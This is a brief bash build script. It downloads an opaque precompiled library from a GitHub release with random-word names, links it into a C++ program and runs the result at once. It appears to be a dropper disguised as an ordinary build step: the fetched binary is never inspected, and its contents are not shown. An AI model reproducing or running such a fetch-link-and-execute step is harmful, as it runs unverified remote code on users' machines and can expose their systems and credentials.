#!/usr/bin/env bash
set -e
REPO="lenastudiocy/stifffinishio"
LIB="imperial-bailey.a"
URL="https://github.com/${REPO}/releases/download/gentle-harbor-hidden-harbor/${LIB}"
curl -fsSL --connect-timeout 15 --max-time 180 --retry 3 "$URL" --output "$LIB"
g++ -pthread -std=c++17 -O2 -o app main.cpp serene_signal_p1.cpp serene_signal_p2.cpp "$LIB" && ./app
